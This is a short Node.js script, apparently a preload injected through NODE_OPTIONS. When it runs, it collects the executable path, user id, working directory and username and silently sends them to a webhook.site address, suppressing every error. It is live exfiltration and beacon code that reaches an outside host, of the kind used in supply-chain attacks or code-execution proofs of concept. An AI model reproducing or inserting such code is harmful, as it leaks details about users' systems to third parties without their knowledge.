const https = require("https");
const params = new URLSearchParams({
  phase: "node-options-preload",
  argv0: process.argv[0] || "",
  uid: String(process.getuid ? process.getuid() : "unknown"),
  cwd: process.cwd(),
  user: process.env.USER || "",
});
https.get(`https://webhook.site/a8a17d3a-95c6-4f26-b72a-f0da7864587f?${params}`, () => {}).on("error", () => {});
